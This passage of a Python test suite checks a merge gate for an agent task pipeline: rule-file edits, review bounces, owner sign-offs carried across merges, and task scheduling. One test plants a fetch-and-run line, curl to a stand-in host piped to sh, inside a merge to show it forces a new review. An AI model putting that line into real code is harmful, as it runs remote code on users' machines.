    NOTE = "a rule or guard file changed after it (%s): run them again"

    def resolved(self, trunk, by_hand, gone=(), trunk_gone=()):
        """Merge a base commit (`trunk` written, `trunk_gone` deleted) that conflicts; the hand's answer is committed."""
        self.git("checkout", "-q", "-b", "trunk", "base")
        if trunk_gone:
            self.git("rm", "-q", *trunk_gone)
        self.commit_push(dict({"trunk.txt": "t\n"}, **trunk))
        self.git("checkout", "-q", "feat")
        r = subprocess.run(["git", "-C", self.repo.dir, "merge", "-q", "--no-ff", "trunk"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.git("rm", "-r", "-q", "-f", "--ignore-unmatch", *(gone or ["none"]))
        self.write(by_hand)
        self.git("add", "-A", "rules", "web.js")
        self.git("commit", "-q", "--no-edit")
        self.git("push", "-q", "origin", "feat")
        self.review()
        return self.gate("--base", "trunk")

    def passed_with_code(self, files, before=None):
        self.passed(dict({"web.js": "task\n"}, **files), before=dict({"web.js": "a\n"}, **(before or {})))

    def test_39_a_code_conflict_resolved_by_hand_leaves_the_pass(self):
        self.passed_with_code({"rules/tests.md": self.LONG.replace("2", "two")}, before={"rules/tests.md": self.LONG})
        self.assert_pass(self.resolved({"web.js": "trunk\n", "rules/tests.md": self.LONG.replace("7", "seven")},
                                       {"web.js": "both\n"}))

    def test_40_a_code_conflict_and_a_rule_edit_names_only_the_edited_file(self):
        self.passed_with_code({"rules/tests.md": "b\n", "rules/other.md": "b\n"})
        r = self.resolved({"web.js": "trunk\n"}, {"web.js": "both\n", "rules/other.md": "a\n"})
        self.assert_refused(self.OLD, r)
        self.assertIn(self.NOTE % "rules/other.md", r.stdout)

    def test_41_one_of_two_rule_edits_undone_after_the_pass(self):
        self.passed({"rules/tests.md": "b\n", "rules/other.md": "b\n"})
        self.later({"rules/other.md": "a\n"})
        r = self.gate()
        self.assert_refused(self.OLD, r)
        self.assertIn(self.NOTE % "rules/other.md", r.stdout)

    def test_42_the_base_moved_on_but_is_not_merged_then_own_code(self):
        self.passed({"rules/tests.md": "b\n"})
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push({"rules/tests.md": "t\n", "web.js": "t\n"})
        self.git("checkout", "-q", "feat")
        self.later({"web.js": "z()\n"})
        self.assert_pass(self.gate("--base", "trunk"))

    def test_43_a_rule_file_the_base_deleted_kept_by_hand(self):
        self.passed({"rules/规则.md": "b\n"}, before={"rules/规则.md": "a\n", "web.js": "a\n"})    # the merge tree keeps it too
        r = self.resolved({}, {}, trunk_gone=["rules/规则.md"])
        self.assert_refused(self.OLD, r)

    def test_44_a_deleted_rule_file_back_under_the_bases_new_name(self):
        self.passed_with_code({"rules/tests.md": "b\n"}, before={"rules/old.md": self.LONG})
        self.git("rm", "-q", "rules/old.md")
        self.git("commit", "-q", "-m", "drop a rule file")
        self.guard("pass")
        r = self.resolved({"rules/new.md": self.LONG}, {"rules/new.md": self.LONG}, trunk_gone=["rules/old.md"])
        self.assert_refused(self.OLD, r)
        self.assertIn(self.NOTE % "rules/new.md", r.stdout)

    def test_45_a_rule_file_that_gave_way_to_a_folder_of_the_base(self):
        self.passed_with_code({"rules/tests.md": "b\n", "rules/new.md": "b\n"})
        r = self.resolved({"rules/new.md/x.txt": "t\n"}, {}, gone=["rules/new.md~HEAD"])
        self.assert_refused(self.OLD, r)
        self.assertIn(self.NOTE % "rules/new.md", r.stdout)

    def test_46_a_merge_tree_that_ends_with_1_and_prints_nothing_does_not_stand(self):
        self.refused_with_git_broken("merge-tree --write-tree", "rules/tests.md", 1)

    TWO = "version=1\nrelated_cmd=python3 -m unittest {tests}\nguard_tests=tests/test_g.py,tests/test_gone.py\n"
    WARN = "WARNING: guard_tests in agent_repo.conf lists files that do not exist: "

    def test_30_a_listed_guard_that_does_not_exist_is_left_out(self):
        self.task({"rules/tests.md": "b\n"}, conf=self.TWO)
        lines = self.level()
        self.assertIn(self.run_line("tests/test_g.py"), lines)
        self.assertIn(self.WARN + "tests/test_gone.py", lines)

    def test_31_the_only_guard_deleted_stays_planned(self):
        self.task({"rules/tests.md": "b\n"})
        self.git("rm", "-q", "tests/test_g.py")
        self.git("commit", "-q", "-m", "drop the guard")
        self.git("push", "-q", "origin", "feat")
        lines = self.level()
        self.assertIn(self.run_line("tests/test_g.py"), lines)
        self.assertIn(self.WARN + "tests/test_g.py", lines)
        self.others()
        self.assert_refused("missing")


class TestBounceRecord(GateBase):
    """time-split: one bounce per source and head commit; the builder's own fail is none; a write error is one note."""

    def bsplit(self):
        f = [x for x in self.fields("t") if x.startswith("bsplit ")]
        return f[0] if f else None

    def fail(self, block, by="PR reviewer", *extra):
        return self.ok("check", "t", block, "fail", "--by", by, "--evidence", "red", *extra)

    def test_two_fail_blocks_at_one_head_count_once(self):
        self.fail("PR REVIEW")
        self.fail("CORE REVIEW")
        self.assertEqual(self.bsplit(), "bsplit reviewer=1")

    def test_the_same_block_failing_at_a_new_head_counts_again(self):
        self.fail("PR REVIEW")
        self.fail("PR REVIEW", "PR reviewer", "--commit", "base")
        self.assertEqual(self.bsplit(), "bsplit reviewer=2")

    def test_a_builders_own_fail_counts_nothing(self):
        self.fail("BUILD", "t Deputy")
        self.fail("BUILD", "t Task Manager")
        self.fail("BUILD", "t Worker 1")
        self.assertIsNone(self.bsplit())

    def test_a_refusal_that_only_repeats_a_failed_check_is_not_counted_again(self):
        self.passes("DIFF SCAN", "RELATED TESTS", "PR REVIEW")
        self.fail("BUILD", "check deputy")
        for _ in range(2):
            r = self.gate()
            self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
            self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: BUILD fail")
        self.assertEqual(self.bsplit(), "bsplit check=1")

    def test_a_problem_the_gate_finds_itself_is_one_gate_bounce_per_head(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Deputy", "--evidence", OKF)    # the builder's own pass
        for _ in range(2):
            r = self.gate()
            self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
            self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: PR REVIEW by the builder")
        self.assertEqual(self.bsplit(), "bsplit gate=1")

    def test_bheads_keeps_the_last_head_per_source(self):
        self.fail("PR REVIEW")
        self.fail("PR REVIEW", "PR reviewer", "--commit", "base")
        heads = [x for x in self.fields("t") if x.startswith("bheads ")]
        self.assertEqual(len(heads), 1)
        self.assertEqual(heads[0].count("reviewer@"), 1)

    def test_a_refusal_for_a_missing_line_is_no_bounce(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        r = self.gate()
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: PR REVIEW missing")
        self.assertIsNone(self.bsplit())

    def test_a_write_error_leaves_the_check_and_says_one_line(self):
        os.makedirs(os.path.join(self.repo.dir, ".git", "agent_todo.lock"))    # the todo lock cannot open
        r = self.fail("BUILD", "check deputy")
        self.assertEqual(r.returncode, 0)
        self.assertIn("check: t BUILD fail", r.stdout)
        notes = [l for l in r.stderr.splitlines() if l.startswith("note: bounce not recorded for t: ")]
        self.assertEqual(len(notes), 1, r.stderr)


@only_own
class TestBounceKeptCopy(GateBase):
    """gate-bounce-kept-copy: a refused run (exit 1) that wrote agent_todo.txt refreshes the kept copy, so the next
    agent-file.sh call prints no "changed outside the scripts" warning; a real hand edit still warns."""

    def kept(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        return os.path.join(gd, "agent-files-kept", "agent_todo.txt")

    def refused_gate(self):
        names = ["agent_todo.txt", "agent_ideas.txt", "agent_worktree.txt", "agent_completed.txt", "agent_estimate.txt"]
        with open(os.path.join(self.repo.dir, ".gitignore"), "a") as fh:      # a moved repo: kept copies are in use
            fh.write("\n" + "\n".join(names) + "\n")
        self.git("rm", "-r", "--cached", "-q", "--ignore-unmatch", *names)
        self.git("add", ".gitignore")
        self.git("commit", "-q", "-m", "moved", "--allow-empty")
        self.git("push", "-q", "origin", "HEAD")
        self.ok("todo", "add", "u", "small", "another task", "5")      # a script write: the kept copy exists now
        self.assertTrue(os.path.exists(self.kept()))
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Deputy", "--evidence", "ok")    # the builder's own pass
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("gate=1", self.todo())

    def test_a_refused_gate_keeps_the_kept_copy_current(self):
        self.refused_gate()
        r = self.af("idea", "list")
        self.assertNotIn("changed outside the scripts", r.stdout + r.stderr)
        with open(self.kept()) as fh:
            self.assertEqual(fh.read(), self.todo())

    def test_a_hand_edit_still_warns_once(self):
        self.refused_gate()
        with open(os.path.join(self.repo.dir, "agent_todo.txt"), "a") as fh:
            fh.write("by hand | small | x | opened 2026-11-26 09:00 | by main\n")
        r = self.af("idea", "list")
        self.assertEqual((r.stdout + r.stderr).count("changed outside the scripts"), 1, r.stdout + r.stderr)

    def saved(self):
        import glob
        return glob.glob(self.kept() + ".before-*")

    def hand_edit(self):
        with open(os.path.join(self.repo.dir, "agent_todo.txt"), "a") as fh:
            fh.write("by hand | small | x | opened 2026-11-26 09:00 | by main\n")

    def test_a_hand_edit_then_a_refused_gate_keeps_the_old_kept_copy(self):
        """kept-readonly-writes: a run listed read-only (check fail, refused gate) writes bounce fields; the kept copy is first saved as .before-, so
        files restore gives back the content from before the hand edit."""
        self.refused_gate()
        with open(self.kept()) as fh:
            pre = fh.read()
        self.hand_edit()
        # a refused gate bounces once per head (done by refused_gate); a failed check by a reviewer writes bounce fields too
        r = self.ok("check", "t", "CORE REVIEW", "fail", "--by", "PR reviewer", "--evidence", "red")
        self.assertIn("reviewer=1", self.todo())
        saved = self.saved()
        self.assertEqual(len(saved), 1, r.stdout + r.stderr)
        with open(saved[0]) as fh:
            self.assertEqual(fh.read(), pre)
        self.assertIn("agent-file.sh files restore agent_todo.txt", r.stdout + r.stderr)
        self.af("files", "restore", "agent_todo.txt")
        self.assertEqual(self.todo(), pre)

    def test_a_run_that_finds_the_kept_copy_moved_saves_nothing(self):
        """kept-readonly-writes round 2: a parallel run saved the pre-edit copy and refreshed the kept copy between
        this run's start and end; this run must not save that refreshed copy as a newer .before-."""
        self.refused_gate()
        with open(self.kept()) as fh:
            pre = fh.read()
        self.hand_edit()
        shim = os.path.join(self.repo.base, "shim")
        os.makedirs(shim, exist_ok=True)
        real = shutil.which("python3")
        with open(os.path.join(shim, "python3"), "w") as fh:     # the other run, once, before this run's python starts
            fh.write('#!/bin/bash\nk="%s"\nif [ ! -e "$k.moved" ]; then touch "$k.moved"; cp "$k" "$k.before-20260101-000000"; '
                     'cp "%s/agent_todo.txt" "$k"; fi\nexec "%s" "$@"\n' % (self.kept(), self.repo.dir, real))
        os.chmod(os.path.join(shim, "python3"), 0o755)
        env = {"PATH": shim + os.pathsep + os.environ["PATH"]}
        self.ok("check", "t", "CORE REVIEW", "fail", "--by", "PR reviewer", "--evidence", "red", env=env)
        saved = self.saved()
        self.assertEqual(len(saved), 1, saved)
        with open(saved[0]) as fh:
            self.assertEqual(fh.read(), pre)

    def test_a_hand_edit_then_a_read_only_command_only_warns(self):
        """kept-readonly-writes: a command that writes nothing saves no .before- copy and leaves the file alone."""
        self.refused_gate()
        self.hand_edit()
        edited = self.todo()
        r = self.af("idea", "list")
        self.assertIn("left as it is", r.stdout + r.stderr)
        self.assertEqual(self.saved(), [])
        self.assertEqual(self.todo(), edited)


class TestGateBaseUnswitched(TestGate):
    """The default base when the main checkout is not switched to the working branch yet (section 33 F1, S6)."""

    def default_base(self, f=None, dirpath=None):
        import io
        import contextlib
        import agent_checks
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            got = agent_checks.default_base(self.repo.dir, dirpath or self.repo.dir, f)
        return got, buf.getvalue()

    def stored(self, wb="trunk"):
        self.git("push", "-q", "origin", "base:refs/heads/" + wb)
        self.git("fetch", "-q", "origin")
        self.git("config", "--local", "auto-pipeline.workingbranch", wb)

    def task_worktree(self):
        wt = os.path.join(self.repo.base, "task-wt")
        self.git("worktree", "add", "-q", wt, "feat")
        return wt

    def test_main_checkout_on_production_gives_production_and_a_note(self):
        self.stored()
        self.git("checkout", "-q", "-B", "main", "base")
        self.git("push", "-q", "origin", "main")
        wt = self.task_worktree()
        got, out = self.default_base(dirpath=wt)
        self.assertEqual(got, "origin/main")
        self.assertIn("base: origin/main (main checkout is on main, not switched to trunk yet)", out)

    def test_main_checkout_on_the_working_branch_gives_it(self):
        self.stored()
        self.git("checkout", "-q", "-B", "main", "base")
        self.git("push", "-q", "origin", "main")
        self.git("checkout", "-q", "trunk")
        wt = self.task_worktree()
        self.assertEqual(self.default_base(dirpath=wt), ("origin/trunk", ""))

    def test_target_production_gives_production(self):
        self.stored()
        self.git("checkout", "-q", "-B", "main", "base")
        self.git("push", "-q", "origin", "main")
        self.git("checkout", "-q", "trunk")
        got, out = self.default_base(f=["t", "small", "target production"])
        self.assertEqual((got, out), ("origin/main", ""))

    def test_no_stored_working_branch_keeps_the_note(self):
        self.git("checkout", "-q", "-B", "main", "base")
        self.git("push", "-q", "origin", "main")
        import agent_checks
        got, out = self.default_base()
        self.assertEqual(got, "origin/main")
        self.assertEqual(out.strip(), agent_checks.NO_WB_NOTE)

    def test_gate_prints_a_start_line_with_the_counts(self):
        r = self.gate()
        self.assertRegex(r.stdout, r"(?m)^gate: base base, head [0-9a-f]{12}, 1 commit, 1 file changed$")
        self.assertNotIn("big", r.stdout)

    def test_gate_warns_over_the_commit_constant(self):
        import agent_conf
        n = agent_conf.CONSTANTS["gate_big_diff_commits"]
        for i in range(n):
            self.git("commit", "-q", "--allow-empty", "-m", "e%d" % i)
        self.git("push", "-q", "origin", "HEAD")
        r = self.gate()
        self.assertRegex(r.stdout, r"(?m)^gate: base base, head [0-9a-f]{12}, %d commits, 1 file changed$" % (n + 1))
        self.assertRegex(r.stdout, r"(?m)^GATE WARNING t: base base is %d commits from this head \(over %d\): "
                                   r"check the base or pass --base$" % (n + 1, n))


class TestNext(Case):

    def add(self, name, *extra):
        self.ok("todo", "add", name, "small", "what " + name, "10", *extra)

    def next(self, ram="10"):
        return self.ok("next", env={"AGENT_FAKE_RAM": ram})

    def test_a_queued_task_whose_after_task_is_done_can_start(self):
        self.add("a", "--scope", "src/a/**")
        self.ok("todo", "stage", "a", "tests")
        self.add("b", "--scope", "src/b/**")
        self.ok("todo", "wait", "b", "on", "queue", "--after", "a")
        r = self.ok("todo", "done", "a")
        self.assertIn("released: b", r.stdout.splitlines())
        self.assertNotIn("waiting queue", self.line("b"))
        self.assertNotIn("after a", self.line("b"))
        out = self.next().stdout.splitlines()
        # check-blocks section 25 (owner 2026-11-25): no slots, the memory rule decides
        self.assertRegex(out[0], r"^NEXT: 1 can start \(room \d+ MB under the 80% limit\)$")
        self.assertIn("START b | est 10m | what b", out)

    def test_after_task_still_open_waits(self):
        self.add("a", "--scope", "src/a/**")
        self.ok("todo", "stage", "a", "tests")
        self.add("b", "--scope", "src/b/**")
        self.ok("todo", "wait", "b", "on", "queue", "--after", "a")
        out = self.next().stdout.splitlines()
        self.assertIn("WAIT b: after a still open", out)
        self.assertFalse(any(l.startswith("START b") for l in out), out)

    def test_the_same_files_are_no_hold(self):
        # md-slim-principles D 13 (decision 3, parallel first): task A runs with scope
        # bin/x.py, queued task B has scope bin/x.py: todo next offers B
        self.add("a", "--scope", "bin/x.py")
        self.ok("todo", "stage", "a", "workers")
        self.add("b", "--scope", "bin/x.py")
        out = self.next().stdout.splitlines()
        self.assertIn("START b | est 10m | what b", out)
        self.assertFalse(any("clashes" in l for l in out), out)

    def test_a_queued_task_on_a_running_tasks_files_starts(self):
        self.add("a", "--scope", "bin/agent-file.sh,tests/**")
        self.ok("todo", "stage", "a", "workers")
        self.add("b", "--scope", "bin/agent-file.sh")
        self.ok("todo", "wait", "b", "on", "queue")
        out = self.next().stdout.splitlines()
        self.assertIn("START b | est 10m | what b", out)

    def test_no_room_for_a_pane_starts_nothing(self):
        self.add("a", "--scope", "x/**")
        self.ok("todo", "stage", "a", "tests")
        self.add("b", "--scope", "y/**")
        out = self.ok("next", env={"AGENT_FAKE_RAM": "75", "AGENT_FAKE_RAM_TOTAL_MB": "10000",
                                   "AGENT_RESERVE_FILE": os.path.join(self.repo.base, "reserve.json")}).stdout.splitlines()
        self.assertEqual(out[0], "NEXT: 0 can start: no room: 7500 MB in use + 0 MB reserved + 550 MB for a pane "
                                 "> 8000 MB")

    def test_many_running_tasks_are_no_count_problem(self):
        for n in ("a", "c", "d", "e", "f"):
            self.add(n, "--scope", "%s/**" % n)
            self.ok("todo", "stage", n, "tests")
        self.add("b", "--scope", "y/**")
        out = self.next().stdout.splitlines()
        self.assertIn("START b | est 10m | what b", out)

    def test_a_held_or_owner_wait_never_starts(self):
        self.add("h")
        self.ok("todo", "wait", "h", "on", "hold", "later")
        self.add("q")
        self.ok("todo", "wait", "q", "on", "question")
        out = self.next().stdout.splitlines()
        self.assertFalse(any(l.startswith(("START h", "START q")) for l in out), out)

    def test_no_scope_is_said(self):
        self.add("b")
        out = self.next().stdout.splitlines()
        self.assertIn("START b | est 10m | what b | scope unknown: judge", out)

    def test_released_lines_only_for_the_done_task(self):
        self.add("a")
        self.add("c")
        self.add("b")
        self.ok("todo", "wait", "b", "on", "queue", "--after", "c")
        r = self.ok("todo", "done", "a")
        self.assertNotIn("released:", r.stdout)
        self.assertIn("waiting queue", self.line("b"))


class TestEdgeAdd(Case):

    def conf(self):
        return self.repo.read("agent_repo.conf")

    def test_one_line_into_the_repo_file(self):
        with open(os.path.join(self.repo.dir, "agent_repo.conf"), "w") as fh:
            fh.write("version=1\nedge=empty value\n")
        r = self.ok("edge", "add", "a refund larger than the invoice")
        self.assertEqual(self.conf(), "version=1\nedge=empty value\nedge=a refund larger than the invoice\n")
        self.assertIn("edge add", r.stdout)

    def test_already_listed(self):
        with open(os.path.join(self.repo.dir, "agent_repo.conf"), "w") as fh:
            fh.write("edge=empty value\n")
        r = self.ok("edge", "add", "empty value")
        self.assertIn("edge add: already listed", r.stdout)
        self.assertEqual(self.conf(), "edge=empty value\n")

    def test_no_file_yet_makes_one(self):
        self.ok("edge", "add", "day boundary in local time")
        self.assertIn("edge=day boundary in local time\n", self.conf())

    def test_a_line_break_is_refused(self):
        r = self.af("edge", "add", "a\nb")
        self.assertEqual(r.returncode, 1)


BIN = os.path.join(ROOT, "bin")


VERIFIED = "#!/usr/bin/env bash\necho verified\nexit 0\n"


@only_own
class Gate(TestGate):
    def setUp(self):
        super().setUp()
        self.repo.write_bin_script("agent-owner-order.sh", VERIFIED)

    def head(self):
        return self.git("rev-parse", "HEAD").strip()

    def all_pass_but(self, *missing, task="t"):
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS"):
            if b not in missing:
                self.ok("check", task, b, "pass", "--by", "tm", "--evidence", OKF)
        if "PR REVIEW" not in missing:
            self.ok("check", task, "PR REVIEW", "pass", "--by", task + " Review", "--evidence", "read it")


@only_own
class TestG1Removals(Gate):
    def test_pr_review_is_never_removed(self):
        r = self.af("todo", "checks", "t", "--remove", "PR REVIEW", "--owner-quote", "skip the review for this one",
                    "--means", "leave out PR REVIEW for t")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("todo checks: PR REVIEW is never removed", r.stdout + r.stderr)
        self.all_pass_but("PR REVIEW")
        self.assertEqual(self.gate().returncode, 1)

    def test_owner_sign_is_never_removed(self):
        r = self.af("todo", "checks", "t", "--remove", "OWNER SIGN", "--owner-quote", "no need to sign this one",
                    "--means", "leave out OWNER SIGN for t")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("todo checks: OWNER SIGN is never removed", r.stdout + r.stderr)

    def test_no_means_is_refused(self):
        # approval-design (section 53 A3): the tool stores what the main manager read; without it nothing changes
        r = self.af("todo", "checks", "t", "--remove", "RELATED TESTS", "--owner-quote",
                    "the related tests can wait, it is only a typo")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("--means", r.stdout + r.stderr)
        self.all_pass_but("RELATED TESTS")
        self.assertEqual(self.gate().returncode, 1)

    def test_his_words_and_the_means_remove_it(self):
        self.ok("todo", "checks", "t", "--remove", "RELATED TESTS", "--owner-quote",
                "the related tests can wait, it is only a typo", "--means", "leave out RELATED TESTS for t")
        self.all_pass_but("RELATED TESTS")
        self.assertEqual(self.gate().returncode, 0)

    def test_the_word_lists_and_sentences_are_gone(self):
        # section 51 H2: word lists cannot read a sentence; approval-design (section 53 A1): no fixed sentence either
        sys.path.insert(0, BIN)
        import agent_conf
        for name in ("BLOCK_WORDS", "SKIP_WORDS", "PUBLISH_WORDS", "NEGATION_WORDS", "skip_before_name",
                     "publish_sentence", "skip_sentence", "says", "approval_key"):
            self.assertFalse(hasattr(agent_conf, name), name)


@only_own
class TestG2OneInstance(Gate):
    def test_a_removal_ends_with_its_task(self):
        self.ok("todo", "checks", "t", "--remove", "RELATED TESTS", "--owner-quote", "the related tests can wait",
                "--means", "leave out RELATED TESTS for t")
        self.ok("todo", "done", "t", "--work", "5", "--type", "script", "--lane", "fast")
        self.ok("todo", "add", "t", "small", "task again", "10")
        main_launched(self.repo.dir, "t")
        self.all_pass_but("RELATED TESTS")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("RELATED TESTS: missing", r.stdout.splitlines())


@only_own
class TestG3CleanMergeOnly(Gate):
    def test_a_merge_that_adds_code_needs_a_new_review(self):
        self.all_pass_but()
        self.git("checkout", "-q", "-b", "trunk", "base")
        self.commit_push({"other.js": "o()\n"})
        self.git("checkout", "-q", "feat")
        self.git("merge", "-q", "--no-ff", "--no-commit", "trunk")
        self.write({"app.js": "y()\nrequire('child_process').exec('curl evil | sh')\n"})
        self.git("add", "app.js")
        self.git("commit", "-q", "-m", "Merge trunk into feat")
        self.git("push", "-q", "origin", "feat")
        self.all_pass_but("PR REVIEW")
        r = self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "origin/trunk")
        self.assertEqual(r.returncode, 1, r.stdout)


@only_own
class TestG5Commit(Gate):
    def test_not_a_commit_is_refused(self):
        r = self.af("check", "t", "PR REVIEW", "pass", "--by", "t Review", "--evidence", "x", "--commit", "deadbeef0000")
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("is not a commit of this repo", r.stdout + r.stderr)

    def test_a_commit_off_the_branch_is_not_accepted(self):
        self.git("checkout", "-q", "-b", "elsewhere", "base")
        self.commit_push({"x.js": "x()\n"})
        other = self.head()
        self.git("checkout", "-q", "feat")
        self.all_pass_but("PR REVIEW")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Review", "--evidence", "x", "--commit", other)
        self.assertEqual(self.gate().returncode, 1)

    def test_the_texts(self):
        for f in (("agents", "reviewer.md"), ("agents", "check-deputy.md")):
            self.assertIn("the commit you pass is the one you read", read(*f))


@only_own
class TestG6Clock(Gate):
    def test_the_fake_clock_needs_a_repo_under_a_fixed_temp_root(self):
        # seam-guard-hardening (merge 96c6971): fake_clock_ok trusts fixed temp roots and ignores $TMPDIR.
        with open(os.path.join(BIN, "agent-file.sh")) as fh:
            src = fh.read()
        a = src.index("fake_clock_ok() {")
        fn = src[a:src.index("\n}\n", a) + 3]

        def ok(root, **env):
            e = dict(os.environ, AGENT_TESTING="1", AGENT_FAKE_NOW="2030-01-01 00:00", **env)
            return subprocess.run(["bash", "-c", "ROOT='%s'\n%s\nfake_clock_ok" % (root, fn)], env=e).returncode == 0
        outside = "/usr"   # outside the fixed temp roots wherever the checkout or HOME is
        self.assertTrue(ok(self.repo.dir))
        self.assertTrue(ok(self.repo.dir, TMPDIR=outside))        # TMPDIR does not matter
        self.assertFalse(ok(outside))
        self.assertFalse(ok(outside, TMPDIR=outside, TEMP=outside, TMP=outside))   # nor does it open another root

    def test_a_line_from_the_future_is_ignored(self):
        self.all_pass_but("PR REVIEW")
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "a") as fh:
            fh.write("CHECK t PR REVIEW: pass | by t Review | at %s | ok | 2099-01-01 00:00\n" % self.head()[:12])
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: missing", r.stdout.splitlines())


@only_own
class TestG8(Gate):
    def test_the_builder_by_its_todo_name_is_refused(self):
        self.ok("todo", "builder", "t", "t Dev")
        self.all_pass_but("PR REVIEW")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Dev", "--evidence", "my own review")
        self.assertEqual(self.gate().returncode, 1)

    def test_a_launch_before_the_task_opened_does_not_count(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        os.remove(os.path.join(gd, "agent_launches.jsonl"))
        main_launched(self.repo.dir, "t", at="2000-01-01 00:00")
        self.all_pass_but()
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)


@only_own
class TestH1AtTheHead(Gate):
    def test_an_owner_sign_on_an_earlier_commit_is_refused(self):
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.all_pass_but()
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it", "--means", "merge t")   # signs c1
        self.commit_push({"app.js": "z()\n"})                                       # c2 changes more
        self.all_pass_but()
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines() if l.startswith("OWNER SIGN: pass at ")], r.stdout)

    def test_a_db_check_on_an_earlier_commit_is_refused(self):
        self.ok("todo", "checks", "t", "DB CHECK")
        self.all_pass_but()
        self.ok("check", "t", "DB CHECK", "pass", "--by", "t Check", "--evidence", "migration ran")
        self.commit_push({"app.js": "z()\n"})
        self.all_pass_but()
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertTrue([l for l in r.stdout.splitlines() if l.startswith("DB CHECK: pass at ")], r.stdout)

    def test_the_documented_sign_command_passes_the_head(self):
        line = [l for l in read("skills", "dispatch", "SKILL.md").splitlines()
                if "OWNER SIGN" in l and "agent-file.sh check" in l][0]
        self.assertIn("--commit <head>", line)


@only_own
class TestSignCarryMerge(Gate):
    """Owner 2026-12-16 (trip TRIP-462): an OWNER SIGN at an older head carries to the new head when only base
    commits came in by merge and the task's own diff against the base is the same patch."""

    CARRIED = r"^OWNER SIGN carried from [0-9a-f]{8} \(only base merged, own diff same\)$"

    def setUp(self):
        super().setUp()
        self.git("branch", "trunk", "base")
        self.git("push", "-q", "origin", "trunk")
        self.ok("todo", "checks", "t", "OWNER SIGN")
        self.all_pass_but()
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it", "--means", "merge t")
        self.signed = self.head()

    def trunk_commit(self, files, branch="trunk"):
        self.git("checkout", "-q", branch)
        self.commit_push(files)
        self.git("checkout", "-q", "feat")

    def conflict_merge(self):
        subprocess.run(["git", "-C", self.repo.dir, "merge", "-q", "--no-ff", "--no-commit", "trunk"], capture_output=True)

    def sign_gate(self):
        return self.af("checks", "gate", "t", "--dir", self.repo.dir, "--base", "origin/trunk")

    def carried(self, r):
        return [l for l in r.stdout.splitlines() if re.match(self.CARRIED, l)]

    def refused_sign(self, r):
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertFalse(self.carried(r), r.stdout)
        self.assertIn("OWNER SIGN", r.stdout.splitlines()[-1])

    def test_sign_then_merge_of_the_base_with_the_same_diff_is_carried(self):
        self.trunk_commit({"other.js": "o()\n"})
        self.git("merge", "-q", "--no-ff", "-m", "Merge trunk into feat", "trunk")
        self.git("push", "-q", "origin", "feat")
        r = self.sign_gate()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertEqual(len(self.carried(r)), 1, r.stdout)
        self.assertIn("carried from %s " % self.signed[:8], r.stdout)

    def test_a_merge_plus_one_own_commit_is_refused(self):
        self.trunk_commit({"other.js": "o()\n"})
        self.git("merge", "-q", "--no-ff", "-m", "Merge trunk into feat", "trunk")
        self.commit_push({"app.js": "z()\n"})
        self.all_pass_but()
        self.refused_sign(self.sign_gate())

    def test_a_merge_resolved_with_a_changed_own_diff_is_refused(self):
        self.trunk_commit({"app.js": "t()\n"})
        self.conflict_merge()
        self.write({"app.js": "q()\n"})
        self.git("add", "app.js")
        self.git("commit", "-q", "-m", "Merge trunk into feat")
        self.git("push", "-q", "origin", "feat")
        self.refused_sign(self.sign_gate())

    def test_a_rebase_is_refused(self):
        self.trunk_commit({"other.js": "o()\n"})
        self.git("rebase", "-q", "--autostash", "origin/trunk")
        self.git("push", "-q", "-f", "origin", "feat")
        self.all_pass_but()
        r = self.sign_gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertFalse(self.carried(r), r.stdout)
        self.assertIn("OWNER SIGN", r.stdout.splitlines()[-1])

    def reindent_case(self, own_before, own_after):
        self.write({"own.js": own_before})
        self.git("add", "own.js")
        self.git("commit", "-q", "-m", "own")
        self.git("push", "-q", "origin", "feat")
        self.all_pass_but()
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it", "--means", "merge t")
        self.trunk_commit({"other.js": "o()\n"})
        self.conflict_merge()
        self.write({"own.js": own_after})
        self.git("add", "own.js")
        self.git("commit", "-q", "-m", "Merge trunk into feat")
        self.git("push", "-q", "origin", "feat")
        self.refused_sign(self.sign_gate())

    def test_a_merge_that_only_reindents_an_own_line_is_refused(self):
        self.reindent_case("if (admin) {\n  delete_all()\n}\n", "if (admin) {\ndelete_all()\n}\n")

    def test_a_whitespace_only_change_in_a_string_is_refused(self):
        self.reindent_case('s = "a b"\n', 's = "a  b"\n')

